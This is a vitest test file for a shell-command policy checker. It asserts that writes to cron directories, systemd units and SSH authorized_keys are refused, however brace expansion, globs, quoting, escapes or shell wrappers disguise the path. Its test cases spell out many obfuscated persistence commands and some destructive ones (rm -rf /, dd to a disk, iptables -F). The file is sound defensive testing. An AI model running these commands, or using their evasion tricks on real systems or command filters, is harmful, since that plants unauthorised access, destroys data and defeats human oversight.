import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import {
  findNeverAllowedShellTarget,
  findNeverAllowedWriteTarget,
  neverAllowedWriteLabel,
} from '../../../src/policy/never-allowed-writes.js';
import { classifyCommand, findForbiddenMatch, isForbidden, readCommand } from '../../../src/policy/classifier.js';
import { ExpansionBudget } from '../../../src/policy/shell-word.js';
import { PolicyEngine, DEFAULT_RULES } from '../../../src/policy/engine.js';
import { makeProfile } from '../../fixtures/profile.js';
import { cpuMs, growthRatio } from './cpu-cost.js';

/**
 * A shell write target is a word the shell expands before it opens the file: a brace
 * expansion is rewritten from the text alone, and a glob is matched against the names
 * that exist on the host. The never-allowed check reads the target the way the shell
 * will, not only the way it is spelled. An upload tool's remote path is not expanded
 * by anything, so it stays a literal path.
 */

const CRON = neverAllowedWriteLabel('/etc/cron');
const SYSTEMD = neverAllowedWriteLabel('/etc/systemd');
const KEYS = neverAllowedWriteLabel('authorized_keys');
const TOO_LARGE = 'a command too large to read: its brace expansion, its nested commands or its list of write targets';

const FAMILY: Record<string, string> = {
  [CRON]: '/etc/cron', [SYSTEMD]: '/etc/systemd', [KEYS]: 'authorized_keys', [TOO_LARGE]: 'oversized-expansion',
};

/** The family a redirect to `word` is refused for, the word read as the shell reads it. */
function target(word: string): string | null {
  const label = findForbiddenMatch(`echo x > ${word}`);
  return label === null ? null : FAMILY[label] ?? label;
}

describe('expanding write targets (findForbiddenMatch)', () => {
  it.each([
    // Brace expansion, comma lists and sequences.
    ['echo k | tee -a ~/.ssh/authorized_keys{,}', KEYS],
    ['cp k ~/.ssh/authorized_keys{1..2}', KEYS],
    ['echo x > /etc/{tmp,cron.d}/job', CRON],
    // Globs in the part of the path that names the family.
    ['echo k >> ~/.ssh/authorized_key[s]', KEYS],
    ['cp k /root/.ss?/authorized_keys', KEYS],
    ['tee -a ~/.ssh/auth*', KEYS],
    ['cp job /e?c/cron.d', CRON],
    ['cp job /*/cron.d/', CRON],
    ['cp unit /e?c/systemd/system/x.service', SYSTEMD],
    // With the relative and home readings, and a destination directory.
    ['cp job ../../e?c/cron.d/', CRON],
    ['cp authorized_key[s] ~/.ssh/', KEYS],
    // Braces in the arguments, expanded into the words the command runs with.
    ['cp {k,/root/.ssh/authorized_keys}', KEYS],
    ['dd {of=/root/.ssh/authorized_keys,if=k}', KEYS],
    ['{cp,k} /root/.ssh/authorized_keys', KEYS],
    ['sudo {tee,-a} /etc/cron.d/x', CRON],
    ['env {cp,k,/etc/cron.d/x}', CRON],
    // A large expansion is still read whole: no group stands in for another.
    ['tee -a /{etc/cron.d,tmp}/x{0..1024}', CRON],
    ['echo x > {/etc/cron.d/x,/tmp/y}{0..1024}', CRON],
    // The word as written, for a shell that leaves the braces alone (escaped, or dash).
    ['cp job /etc/[c\\{]ron[t\\,]a[b\\}]', CRON],
    ["sh -c 'cp job /etc/[c{]ron[t,]a[b}]'", CRON],
    // The systemd names, through each kind of glob.
    ['cp unit /etc/s?stemd/system/x.service', SYSTEMD],
    ['cp unit /etc/[s]ystemd/', SYSTEMD],
    ['cp unit /etc/sys*/system/', SYSTEMD],
    ['cp unit /e*/s*d/', SYSTEMD],
    // A glob segment that can be `..` climbs.
    ['cp job /tmp/.?/etc/cron.d/', CRON],
    ['cp job /tmp/.[.]/etc/cron.d/', CRON],
    ['cp job /tmp/.*/etc/cron.d/', CRON],
    ['cp k ~/.ssh/x/.?/authorized_keys', KEYS],
    ['cp job /a/b/.?/.?/etc/cron.d/', CRON],
    // A source's braces reach the name it is copied under.
    ['cp authorized_key{s,x} ~/.ssh/', KEYS],
    // Descending and stepped sequences.
    ['echo k > ~/.ssh/authorized_keys{3..1}', KEYS],
    ['cp k ~/.ssh/authorized_keys{9..0..7}', KEYS],
    // dotglob: a glob may match the leading dot.
    ['cp k ~/?ssh/authorized_keys', KEYS],
    ['cp k ~/*ssh/authorized_key?', KEYS],
    // Quotes are gone by the time the target is read.
    ["tee -a '/e?c/cron.d/x'", CRON],
    ['echo k > "/root/.ssh/authorized_key[s]"', KEYS],
    ['cp k "/root/.ssh/"{x,authorized_keys}', KEYS],
    // A bracket expression is any one character, whatever is in it and wherever it ends.
    ['cp k ~/.ssh/authorized_key[z-as]', KEYS],
    ['echo k > ~/.ssh/authorized_key[s-]', KEYS],
    ['tee ~/.ssh/authorized_key[!sS]', KEYS],
    ['tee ~/.ssh/authorized_key[0-9]', KEYS],
    ['tee ~/.ssh/authorized_key[s\\]]', KEYS],
    ['tee ~/.ssh/authorized_key[s"]"]', KEYS],
    ['tee ~/.ssh/authorized_key["!"sS]', KEYS],
    ['tee ~/.ssh/authorized_key[[=x=]]s]', KEYS],
    ['tee /etc/[x\\]c]ron.d/job', CRON],
    ['tee /etc/[c[:x]ron[[:punct:]]d/job', CRON],
    ['tee /etc/[cx-[:foo:]]ron.d', CRON],
    // bash closes a group only after a separator: an earlier `}` is text.
    ['echo KEY | tee -a ~/.ssh/authorized_keys{},}', KEYS],
    ['cp /tmp/k /root/.ssh/{},authorized_keys}', KEYS],
    ['cp /tmp/k /root/.ssh/{a}b,authorized_keys}', KEYS],
    ['cp j /etc/{},cron.d/job}', CRON],
    // A quoted or escaped brace, comma or dollar is not syntax to bash.
    ['tee -a /root/.ssh/{x\\},authorized_keys} < k', KEYS],
    ['echo K >> /root/.ssh/{x\\{,authorized_keys}', KEYS],
    ["echo K >> /root/.ssh/{x'}',authorized_keys}", KEYS],
    ['cp /tmp/job /etc/{x\\},cron.d}', CRON],
    ['cp -t /etc/{cron.d,x\\}} /tmp/job', CRON],
    ["echo K >> '$'{x,/root/.ssh/authorized_keys}", KEYS],
    ['cp /tmp/k /root/.ssh/{x\\{,authorized_keys}', KEYS],
    ["cp /tmp/k /root/.ssh/{x'{',authorized_keys}", KEYS],
    // With its quoting ignored too, which only refuses more.
    ["echo x > '/etc/{cron.d,x}/job'", CRON],
    // A target directory joined with what is copied into it.
    ['cp -t /root/.ssh/ authorized_keys', KEYS],
    // Signed sequences.
    ['echo KEY >> ~/.ssh/authorized_keys{+2..2}', KEYS],
    ['echo KEY >> ~/.ssh/authorized_keys{2..+2}', KEYS],
    ['tee -a ~/.ssh/authorized_keys{1..2..+1}', KEYS],
    // A dot-led glob segment can be `.` as well as `..`, in any combination.
    ['cp /tmp/job /etc/.*/cron.d/', CRON],
    ['echo x >> /etc/.*/crontab', CRON],
    ['cp /tmp/u /etc/.*/systemd/system/x.service', SYSTEMD],
    ['cp /tmp/job /e?c/.*/cron.d/', CRON],
    ['cp /tmp/job /etc/.*/.?/cron.d', CRON],
    ['tee /etc/.*/.?/crontab', CRON],
    // A wrapper's option can hide the command until braces expand.
    ['sudo -u {root,tee,/etc/cron.d/x}', CRON],
    ['env -u {X,cp,k,/root/.ssh/authorized_keys}', KEYS],
    // nullglob drops a glob that matches nothing, so a word before it can be the destination.
    ['shopt -s nullglob; cp /tmp/k /root/.ssh/authorized_keys /x*', KEYS],
    ['shopt -s nullglob; mv /tmp/k /root/.ssh/authorized_keys2 /x* /y?', KEYS],
    // Case and a doubled leading slash, with or without a glob elsewhere.
    ['echo x > //ETC/cron.d/x', CRON],
    ['echo x > //ETC/cron.d/x*', CRON],
    // Brace expansion reads the raw word, quotes in it: a quoted or escaped `..` is not a
    // separator, so the group closes at the `}` after the comma.
    ["echo k | tee -a {'..'x},/root/.ssh/authorized_keys}", KEYS],
    ["tee {'..'x},/etc/cron.d/job}", CRON],
    ['tee {\\..x},/etc/cron.d/job}', CRON],
    ["tee -a ~/.ssh/authorized_keys{'..'x},}", KEYS],
    ["cp /tmp/job {'..'x},/etc/cron.d}", CRON],
    ["dd if=/tmp/job of={'..'x},/etc/cron.d/job}", CRON],
    ["echo k > {'..'x},/root/.ssh/authorized_keys}", KEYS],
    // A `{` after an empty quote does not open the text, so `{}` there is no group of its own.
    ["echo x | tee ''{},/etc/cron.d/x}", CRON],
    ['cp /tmp/job ""{},/etc/cron.d}', CRON],
    // bash's comma test for an amble ignores quotes: a quoted comma makes it a list.
    ["cp /tmp/job {/etc/[a',']pt/../cron.d}", CRON],
    ["cp /tmp/job {/etc/cr[o',']n.d/../cron.d/e2scrub_all}", CRON],
    // A quoted blank before `{}` is text, not the blank that makes bash pass `{}` over.
    ['cp /tmp/k "/tmp/ "{},/../root/.ssh/authorized_keys}', KEYS],
    ["echo k > '/tmp/ '{},/../root/.ssh/authorized_keys}", KEYS],
    // `..` just before `}` is no separator: the group closes at the later `}`.
    ['cp /tmp/k /root/.ssh/{x..},authorized_keys}', KEYS],
    ['echo k > /root/.ssh/{x..},authorized_keys}', KEYS],
    // An unquoted brace word that makes an empty word is removed from the argv, as bash does.
    ['cp /tmp/k /root/.ssh/authorized_keys {,}', KEYS],
    ['cp /tmp/job /etc/cron.d {,}', CRON],
    ['mv /tmp/job /etc/cron.d/job {,,}', CRON],
    ['install /tmp/u /etc/systemd/system/x.service {,}', SYSTEMD],
    ['cp -t {,} /etc/cron.d /tmp/job', CRON],
    // A trailing backslash leaves the raw words one longer: the quoting-ignored reading still runs.
    ['cp k {x,/root/.ssh/authorized_keys} \\', KEYS],
    ['cp /tmp/k /root/.ssh/authorized_keys {,} \\', KEYS],
    // A whole `**` segment is any number of directories (zsh by default, bash with globstar).
    ["echo '* * * * * root id' | tee -a /**/e2scrub_all", CRON],
    ['echo x | tee -a /**/systemd/system/ssh.service', SYSTEMD],
    ['echo x | tee -a /**/system/ssh.service', CRON],   // `/*/*/system` can be cron's as well as systemd's
    ['tee -a /**/etc/crontab', CRON],
    ['cp /tmp/job /**/etc/cron.d', CRON],
    ['cp /tmp/x.service /**/etc/systemd/system', SYSTEMD],
    ['tee -a /***/e2scrub_all', CRON],
    ['echo k > /**', CRON],
    // The shell splits words at a space, a tab and a newline; other blanks are characters.
    ['tee {a\u00a0,/etc/cron.d/x}', CRON],
    ['cp k /etc/cro[n\u000b].d/x', CRON],
    ['echo x > {a\u3000,/etc/cron.d/x}', CRON],
    // `$'…'` and `$"…"` are quoting.
    ["cp k $'/etc/cron.d/x'", CRON],
    ['echo x > $"/etc/cron.d/x"', CRON],
    ["tee ~/.ssh/authorized_key$'s'", KEYS],
    ["tee $'/etc/\\x63ron.d/x'", CRON],
    ["bash -c $'tee /etc/cron.d/x'", CRON],
    // Separators after a source are not part of its name.
    ['cp -r /tmp/cron.d/ /etc/', CRON],
    ['cp -r /tmp/r/*/ /etc/', CRON],
    ['cp -r -t /etc /tmp/cron.d/', CRON],
    ['cp --parents .ssh/authorized_keys /root/', KEYS],
    // A glob can expand to a source and a destination by itself.
    ['cp /root/.ssh/a*', KEYS],
    ['mv /root/.ssh/authorized_keys*', KEYS],
    ['cp /root/.ssh/a* /x*', KEYS],
    // An option whose value one system takes and another does not.
    ['cp -RS k /root/.ssh/authorized_keys', KEYS],
    ['cp -S k /root/.ssh/authorized_keys', KEYS],
    ['install -cS k /root/.ssh/authorized_keys', KEYS],
    ['install -fschg k /root/.ssh/authorized_keys', KEYS],
    ['install -fuappnd authorized_keys /root/.ssh/', KEYS],
    ['install --strip- p k /root/.ssh/authorized_keys', KEYS],
    ['cp k /root/.ssh/authorized_keys -S * foo', KEYS],
    // Braces that make the program an interpreter runs, or the command itself.
    ['bash -c {"tee /etc/cron.d/x",}', CRON],
    ["sh -c {'cp k /root/.ssh/authorized_keys',}", KEYS],
    ["bash {-c,'cp k /etc/cron.d/x'}", CRON],
    ['{bash,-c,"tee /etc/cron.d/x"}', CRON],
    ['xargs -I{} sh -c {"tee /etc/cron.d/x",}', CRON],
    ['find . -exec {cp,k,/etc/cron.d/} \\;', CRON],
    ['if true; then {cp,k,/etc/cron.d/x}; fi', CRON],
    ['( tee {a,/etc/cron.d/x} )', CRON],
    ['echo "$(tee {a,/etc/cron.d/x})"', CRON],
    ['{eval,tee,/etc/cron.d/x}', 'invoking a power-state command (shutdown, reboot, halt, poweroff) or eval'],
    ['{shutdown,-h,now}', 'invoking a power-state command (shutdown, reboot, halt, poweroff) or eval'],
    ['dd of={/dev/sda,/tmp/y}', 'dd writing to a block device (of=/dev/…)'],
    // A command word that is a glob.
    ['/bin/c[p] k /etc/cron.d/x', CRON],
    ['t[e]e /etc/cron.d/x', CRON],
    ["/bin/b[a]sh -c 'tee /etc/cron.d/x'", CRON],
    // A substitution in a brace word is skipped whole, its own quoting read.
    ['tee {"$(echo "({")",/etc/cron.d/evil}', CRON],
    ['tee {$(a"$(b\')\')"),/etc/cron.d/x}', CRON],
    // An escaped quote inside double quotes, and quoting ignored in a word with some.
    ["tee {'..'x},\"\\\"\",/etc/cron.d/job}", CRON],
    ["echo k > {'..'x},\"\\\"\",/etc/cron.d/job}", CRON],
    ["tee '/etc/{cron.d,x}/job'", CRON],
    // The same destination twice, the second time with a name that matters.
    ['cp a /root/.ssh; cp authorized_keys /root/.ssh', KEYS],
    [`cp ${Array.from({ length: 70 }, (_, i) => `k${i}`).join(' ')} /root/.ssh; cp authorized_keys /root/.ssh`, KEYS],
    // Redirections attached to their target, and zsh's `>!`.
    ['echo x >{a,/etc/cron.d/x}', CRON],
    ['echo x &>{a,/etc/cron.d/x}', CRON],
    ['echo x 2>>/etc/{cron.d,b}/x', CRON],
    ['echo x >! /etc/cron.d/x', CRON],
    // Every operator, its protected word not the first: zsh writes each word.
    ...['>', '>>', '>|', '>&', '&>', '&>>', '2>', '<>', '>!', '>>!', '>>|', '>>&', '>&!', '>&|', '&>|', '&>!', '&>>|']
      .map((operator): [string, string] => [`echo x ${operator} {/tmp/a,/etc/cron.d/x}`, CRON]),
    // `>!` is `>` and a file `!` to bash, so its words are arguments.
    ['cp >! {k,/etc/cron.d/x}', CRON],
    // And with the braces quoted, which this check reads too.
    ...['>', '>>', '>|', '>&', '&>', '&>>', '2>', '<>', '>!', '>>!', '>>|', '>>&', '>&!', '>&|', '&>|', '&>!', '&>>|']
      .map((operator): [string, string] => [`echo x ${operator} '{/tmp/a,/etc/cron.d/x}'`, CRON]),
    // `\x{…}` is one byte, with or without its `}`.
    ["tee -a ~/.ssh/$'authorized_\\x{16b}eys'", KEYS],
    ["echo K >> ~/.ssh/authorized_key$'\\x{73'", KEYS],
    ["echo K >> ~/.ssh/authorized_keys$'\\x{}junk'", KEYS],
    ["cp k $'/etc/\\x{163}ron.d/x'", CRON],
    ["bash -c $'true \\c\\\\\\ntee /etc/cron.d/x'", CRON],
    // A `'` in "${…}" is a character to the `sh` that bash is.
    [`sh -c "echo \\"\\\${x:-don't}\\"; tee -a ~/.ssh/authorized_{keys,x} < /tmp/k"`, KEYS],
    [`bash --posix -c 'tee "\${x:-'\\''}" /etc/{x,cron.d}/f'`, CRON],
    // An apostrophe in a comment or a here-document opens nothing.
    ["bash -c $'# it\\'s\\necho k >/etc/cron.d/x'", CRON],
    ["bash -c $'# it\\'s\\ntee /etc/{x,cron.d}/f'", CRON],
    ["bash -c $'cat <<E\\nit\\'s\\nE\\necho k >$\\'/etc/cron.d/x\\''", CRON],
    // zsh's sequences of any two characters.
    ['tee ~/.ssh/authorized{_.._}keys', KEYS],
    ['tee {/../}etc/cron.d/x', CRON],
    // A long sequence hides nothing: neither the name one of its values makes, nor what follows it.
    ['tee ~/.ssh/authorized_keys{1..3000}', KEYS],
    ['tee {1..99999} /etc/cron.d/x', CRON],
    ['/bin/?? k /etc/cron.d/', CRON],
    // A verb or its wrapper spelled by a brace, and then a target with a quoted one.
    ["{tee,'/etc/{x,cron.d}/f'}", CRON],
    ["sudo -u {root,tee,'/etc/{x,cron.d}/f'}", CRON],
    ['install -M k /root/.ssh/authorized_keys', KEYS],
    ['cp -t x* -t /etc/cron.d /tmp/k', CRON],
    ['cp -?t -t /etc/cron.d /tmp/k', CRON],
    // `$[ … ]` is one word to bash, blanks and all.
    ["tee /etc/{cron.d,$[ 1 ]}/x", CRON],
    ["echo k | tee ~/.ssh/{authorized_keys,$[ 0 ]}", KEYS],
    ["cp k /etc/cron.d/$[ 1 ]", CRON],
    ["cp k /etc/cron.d/$[ 1 > 2 ]", CRON],
    // zsh drops the backslash of an escape it does not know, and ends the word at a NUL.
    ["tee $'/etc/cr\\on.d/x'", CRON],
    ["echo k >> ~/.ssh/$'authorized_\\keys'", KEYS],
    ["zsh -c 'tee $'\"'\"'/etc/cr\\on.d/x'\"'\"", CRON],
    ["echo k >> ~/.ssh/authorized_keys$'\\0'.bak", KEYS],
    ["echo k >> ~/.ssh/authorized_keys$'\\C-@x'", KEYS],
    ["tee ~/.ssh/{x,authorized_keys}$'\\0'.bak", KEYS],
    // Past 31 bits, `\U` writes nothing in bash.
    ["tee $'/etc/cr\\Uffffffffon.d/x'", CRON],
    ["tee $'/etc/cr\\U80000000on.d/x'", CRON],
    // Text after a comment or a here-document whose quotes would pair with its own.
    ["bash -c $'# say \"hi\\necho \"* * * * * root id\\n\" > /etc/cron.d/x'", CRON],
    ["bash -c $'# don\"t\\necho \"a\\nb\" > /root/.ssh/authorized_keys'", KEYS],
    ["bash -c $'cat <<E\\nit\\'s \"\\nE\\nprintf \\'a\\n\\' > /etc/cron.d/x'", CRON],
    ["bash -c $'cat <<-E\\nit\\'s\\n\\tE\\nprintf \\'a\\n\\' > /etc/cron.d/x'", CRON],
    ["bash -c $'# don\\'t edit\\nprintf \"* * * * * root id\\n\" > /etc/{cron.d,x}/y'", CRON],
    ["bash -c $'bash <<E\\n# it\\'s\\necho \"a\\nb\" > /etc/cron.d/x\\nE'", CRON],
    ["bash -c $'# it\\'s\\nbash <<E\\necho k > /etc/cron.d/x\\nE'", CRON],
    ["bash -c $'# it\\'s\\ncat <<E | dash\\necho k > /etc/cron.d/x\\nE'", CRON],
    // zsh's sequence with an end outside ASCII holds every character between.
    ["tee /etc/{b..é}ron.d/x", CRON],
    ["echo k >> ~/.ssh/authorized_ke{é..b}s", KEYS],
    // Any shell can be the one a glob finds.
    ...['sh', 'bash', 'dash', 'zsh', 'ksh', 'ash', 'mksh', 'rbash', 'yash']
      .map((shell): [string, string] => [`/bin/${shell.slice(0, -1)}[${shell.slice(-1)}] -c 'tee /etc/cron.d/x'`, CRON]),
    ["/bin/da?h -c 'tee /etc/cron.d/x'", CRON],
  ])('%s', (command, label) => {
    expect(findForbiddenMatch(command)).toBe(label);
  });

  it.each([
    'cp *.log /tmp/backup/',              // a glob in a source only
    'echo x > /tmp/out-{a,b}',
    'tee -a ~/notes/*.md',
    'echo x > /etc/{hosts,motd}',          // /etc, but not a family
    'cp k ~/.ssh/known_host?',
    'echo x > ~/{a,b}/authorized',
    'cp job /e?c/hosts',                   // a glob in /etc, outside the families
    'cp k /etc/{x,y}/',
    'tee -a /var/**/app.log',              // no `**` can climb out of /var
    'tee -a /e**/x',                       // `**` inside a segment is a `*`, and `/e*` holds no family name

    'cp job /tmp/.?/hosts',
    'for i in {1..200000}; do echo $i; done',
    'echo {1..200000}',
    "awk '{print $1}' /var/log/x",
    'cp job /etc/.?/hosts',                // `.?` cannot be `.`
    'cp k /tmp/{},x}',
    'cp k /tmp/{+1..3}/',
    'cp k /tmp/{a.._}',                    // to bash still the same text, which reads as a sequence again
    'cp a.log b.log /tmp/dir/*',           // a glob last, nothing protected before it
    'flock tee '.repeat(400),
    // Reading a protected path is not writing one, whatever the options are.
    'cp /etc/crontab /tmp/',
    'cp /etc/crontab /tmp/*',
    'cp -v /etc/crontab /tmp/*',
    'cp -p /etc/crontab /tmp/bak -S .b',
    'cp -a -t /tmp /etc/crontab',
    'cp /etc/hosts /etc/crontab -t /tmp/b',
    'cp --suffix .bak -t /tmp /etc/crontab',
    'install -m 600 /etc/crontab /tmp/*',
    'install -o root -t /tmp /etc/crontab',
    'install -D /etc/crontab /tmp/b/crontab',
    'install -odaemon /etc/crontab /tmp/x',
    'cp ~/.ssh/authorized_keys{,.bak}',
    'cp ~/.ssh/id_[re]* /tmp/',
    'cp notes.txt ~/*/',
    // Quoted text and braces that write nothing.
    "echo $'> /etc/cron.d/x'",
    "git commit -m $'tee -a /etc/cron.d/x'",
    'bash deploy.sh {web,db}',
    'touch /tmp/f{1..200000}',
    '{ echo {1..200000}; }',
    'cp /data/img{1..15000}.jpg /backup/',
    'tee /tmp/x{1..9999999}',
    'bash run.sh {1..5000}',
    'python3 x.py {1..5000}',
    'X={1..100000} ls',
    `echo "it's {a,b}"`,
    // Quoted text of more than one line is one word.
    "echo $'usage:\\n  tool > /etc/cron.d/x' > /tmp/u",
    "printf '%s' $'a\\nb > /etc/systemd/x'",
    "git commit -m $'fix: x\\n\\nnever write > /etc/cron.d/x'",
    "tee $'/etc/cr\\U7fffffffon.d/x'",
  ])('%s is not refused', (command) => {
    expect(findForbiddenMatch(command)).toBeNull();
  });
});

describe('a redirect target, read as the shell reads it', () => {
  it('keeps the literal reading', () => {
    expect(target('/etc/cron.d/x')).toBe('/etc/cron');
    expect(target('/tmp/x')).toBeNull();
  });

  it.each([
    ['~/.ssh/authorized_keys{a..c}', null],
    ['~/.ssh/authorized_key{r..t}', 'authorized_keys'],
    ['/etc/{a,{b,cron.d}}/x', '/etc/cron'],
    ['/etc/cron{.d}/x', '/etc/cron'],      // no comma: a literal brace, still under the prefix
    ['/e{t,x}c/systemd/x', '/etc/systemd'],
  ])('%s', (word, family) => {
    expect(target(word)).toBe(family);
  });

  it('reads a large brace expansion whole, every group at once', () => {
    const groups = '{,x}'.repeat(9);
    expect(target(`/etc/{cron.d,x}/${'{a,b}'.repeat(10)}`)).toBe('/etc/cron');
    expect(target(`/e?c/cron.d/${'{a,b}'.repeat(12)}`)).toBe('/etc/cron');
    expect(target(`~/.ssh${groups}/authorized_keys{,x}`)).toBe('authorized_keys');
    expect(target(`/tmp${groups}/notes{,x}`)).toBeNull();
    expect(target('/{etc/cron.d,tmp}/x{0..1024}')).toBe('/etc/cron');
  });

  it('refuses a target whose expansion is too large to read', () => {
    expect(target(`/tmp/${'{a,b}'.repeat(30)}`)).toBe('oversized-expansion');
  });

  it('reads `..` from a glob segment only where the shell can: one that starts with a dot', () => {
    expect(target('/tmp/.?/etc/cron.d/x')).toBe('/etc/cron');
    expect(target('/tmp/??/etc/cron.d/x')).toBeNull();
    expect(target('/tmp/*/etc/cron.d/x')).toBeNull();
    // Climbing at the first glob segment and not the second lands in the family.
    expect(target('/a/.?/etc/cron.d/.?/x')).toBe('/etc/cron');
  });

  it('keeps the zero padding of a sequence, as bash does', () => {
    // `{01..02}` is 01 02, so these name authorized_keys01 and authorized_keys02.
    expect(target('~/.ssh/authorized_keys{01..02}')).toBeNull();
    expect(target('~/.ssh/authorized_keys{1..2}')).toBe('authorized_keys');
  });

  it('reads a POSIX character class inside a bracket', () => {
    expect(target('~/.ssh/authorized_key[[:alpha:]]')).toBe('authorized_keys');
    expect(target('~/.ssh/authorized_key[![:digit:]]')).toBe('authorized_keys');
    expect(target('/e[[:lower:]]c/cron.d')).toBe('/etc/cron');
    expect(target('~/.ssh/known_host[[:alpha:]]')).toBeNull();
  });

  it('matches without case, as the literal readings do', () => {
    expect(target('~/.ssh/AUTHORIZED_KEY?')).toBe('authorized_keys');
    expect(target('/E?C/CRON.D/job')).toBe('/etc/cron');
  });

  it('knows the crontabs directory and keeps the prefix rule for a globbed segment', () => {
    expect(target('/etc/c?ontabs/root')).toBe('/etc/cron');
    // Whatever `cron?` expands to begins with `cron`, which the prefix covers.
    expect(target('/e?c/cron?')).toBe('/etc/cron');
  });

  it('knows each name under /etc a glob can find', () => {
    for (const name of ['cron', 'cron.d', 'cron.daily', 'cron.hourly', 'cron.weekly', 'cron.monthly', 'cron.yearly',
      'crontab', 'crontabs', 'cron.allow', 'cron.deny']) {
      // No other name fits, and `?ron` begins like none.
      const glob = `?${name.slice(1)}`;
      expect(target(`/etc/${glob}`), glob).toBe('/etc/cron');
    }
    expect(target('/etc/s?stemd')).toBe('/etc/systemd');
    expect(target('/etc/c?on.x')).toBeNull();
  });

  it('joins a source named like a family in either case', () => {
    expect(findForbiddenMatch('cp /tmp/Authorized_Keys /root/.ssh/')).toBe(KEYS);
    expect(findForbiddenMatch('cp -r /tmp/CRON.D /etc/')).toBe(CRON);
    expect(findForbiddenMatch('cp -r /tmp/Systemd /etc/')).toBe(SYSTEMD);
  });

  it('matches a bracket expression as any one character', () => {
    expect(target('~/.ssh/authorized_key[!x]')).toBe('authorized_keys');
    expect(target('~/.ssh/authorized_key[^sS]')).toBe('authorized_keys');
    expect(target('~/.ssh/authorized_keys[0-9]')).toBe('authorized_keys');
    expect(target('~/.ssh/authorized_ke[ys]')).toBeNull();
  });
});

describe('findNeverAllowedShellTarget', () => {
  const find = (path: string, ...bases: string[]) => findNeverAllowedShellTarget([{ path, bases }]);

  it('globs a path whose braces the caller has already expanded, and reads braces as text', () => {
    expect(find('/e?c/cron.d/x')).toBe('/etc/cron');
    expect(find('/etc/{a,cron.d}/x')).toBeNull();
    expect(find('/tmp', 'authorized_keys')).toBeNull();
    expect(find('/root/.ssh', 'x', 'authorized_keys')).toBe('authorized_keys');
    // A backslash separates segments too, for the `.`/`..` readings of a dot-led glob.
    expect(find('/tmp\\.?\\etc\\cron.d\\x')).toBe('/etc/cron');
  });

  it('answers for the first target that names a family', () => {
    expect(findNeverAllowedShellTarget([])).toBeNull();
    expect(findNeverAllowedShellTarget([
      { path: '/tmp/x', bases: [] }, { path: '/etc/systemd', bases: [] }, { path: '/etc/cron.d', bases: [] },
    ])).toBe('/etc/systemd');
  });

  it('checks a repeated path once, and charges every joined one', () => {
    const target = { path: '/tmp/x', bases: ['cron'] };
    const often = Array<typeof target>(10).fill(target);
    // Two paths checked (5 readings each) and ten joined.
    const cost = 5 * 7 + 5 * 12 + 10 * 11;
    expect(findNeverAllowedShellTarget(often, new ExpansionBudget(cost))).toBeNull();
    expect(findNeverAllowedShellTarget(often, new ExpansionBudget(cost - 1))).toBe('oversized-expansion');
  });
});

describe('the class of a command its braces or quoting spell', () => {
  it.each([
    ['bash -c {"sudo id",}', 'privileged'],
    ["bash -c $'sudo id'", 'privileged'],
    ['bash -c {"ls",}', 'safe'],
    ['echo {a,b}', 'safe'],
    // The reading with quotes ignored only finds more of what is never allowed.
    ['cp "/etc/nginx/nginx.conf"{,.$(date +%F)}', 'safe'],
    ['cp "$f"{,.$(date +%F)}', 'safe'],
    ['cp "$dir/app.jar"{,.$(date +%s)}', 'safe'],
    ['cp "$HOME/.bashrc"{,.`date +%F`}', 'safe'],
    ['x {a.._}', 'safe'],
    // Too large to rewrite, so what it runs is not known.
    [`reboot ${'{a,b}'.repeat(30)}; bash -c {"sudo id",}`, 'privileged'],
    [`touch ${'{a,b}'.repeat(11)}; parallel 'bash -c {"sudo id",}'`, 'privileged'],
  ])('%s is %s', (command, expected) => {
    expect(classifyCommand(command).class).toBe(expected);
  });
});

describe('braces before what another rule reads', () => {
  const pads = ['{1..99999}', '{a..z}{a..z}', '{,}'.repeat(12)];

  it.each(pads)('hide nothing from it: %s', (pad) => {
    expect(isForbidden(`rm -rf {/,x${pad}}`)).toBe(true);
    expect(isForbidden(`chmod -R 777 {/,x${pad}}`)).toBe(true);
    expect(isForbidden(`chown -R u {/,x${pad}}`)).toBe(true);
    expect(isForbidden(`iptables {-F,x${pad}}`)).toBe(true);
    expect(isForbidden(`systemctl {reboot,x${pad}}`)).toBe(true);
    // `privileged` where the line is too large to rewrite.
    expect(['destructive', 'privileged']).toContain(classifyCommand(`rm -rf {/srv,x${pad}}`).class);
    expect(['destructive', 'privileged']).toContain(classifyCommand(`find . {-delete,x${pad}}`).class);
  });
});

describe('the cost of reading a target, with its answer', () => {
  /** An ordinary line of the size that can be sent, with a brace list in every word. */
  const ordinary = `tee ${'/srv/{a,b} '.repeat(450)}`;
  const once = { samples: 1, minTotalMs: 0, maxRuns: 1 };

  /**
   * How many times the cost of the ordinary line `read` takes, at most. A ratio and not a
   * time: coverage makes both some three times slower, and a CI runner is slower again.
   * The slowest line measures 220 with coverage and without it, which is about a second.
   */
  const most = 400;

  /** The lowest of up to three ratios, each read back to back; the first under the bound will do. */
  const timesOrdinary = (read: () => unknown): number => {
    readCommand(ordinary);
    let lowest = Infinity;
    for (let attempt = 0; attempt < 3 && lowest >= most; attempt++) {
      const base = cpuMs(() => readCommand(ordinary), { samples: 3, minTotalMs: 30 });
      lowest = Math.min(lowest, cpuMs(read, once) / base);
    }
    return lowest;
  };

  it.each([
    ['star runs', `echo k > ~/.ssh/${'*'.repeat(4000)}y`, null],
    ['star runs that match', `echo k > ~/.ssh/${'*'.repeat(4000)}s`, KEYS],
    ['`[[:` runs', `echo k > ~/.ssh/authorized_key${'[[:'.repeat(1500)}x]`, KEYS],
    ['an unclosed bracket run', `echo k > /tmp/${'['.repeat(4900)}`, null],
    ['single-value groups', `echo k > /tmp/${'{1..1}'.repeat(800)}`, null],
    ['a huge sequence after a family', 'echo x > /etc/cron.d/x{1..99999999}', CRON],
    ['a huge sequence elsewhere', 'echo x > /tmp/{1..99999999}', null],
    // bash runs the expanded words: the last is the destination, the rest are sources.
    ['many sources and a braced destination',
      `cp ${Array.from({ length: 600 }, (_, i) => `k${i}`).join(' ')} /tmp/${'{a,b}'.repeat(10)}/`, null],
    ['many `.?` segments', `echo x > /tmp/${'.?/'.repeat(3000)}x`, TOO_LARGE],
    ['an unclosed brace run before a separator', `echo x > /tmp/${'{'.repeat(3000)},}`, TOO_LARGE],
    ['nested `.*` segments', `cp k /etc/${'.*/'.repeat(12)}cron.d`, TOO_LARGE],
    ['a few `.*` segments', `cp k /etc/${'.*/'.repeat(4)}cron.d`, CRON],
    ['one source many times and a braced destination',
      `cp ${'k '.repeat(2000)}/tmp/${'{a,b}'.repeat(9)}/`, null],
    ['`{,}` words for tee', `tee ${'{,}'.repeat(17)}`, null],
    // A sequence past what bash's integers hold is text, and spends nothing that could
    // let the next word through.
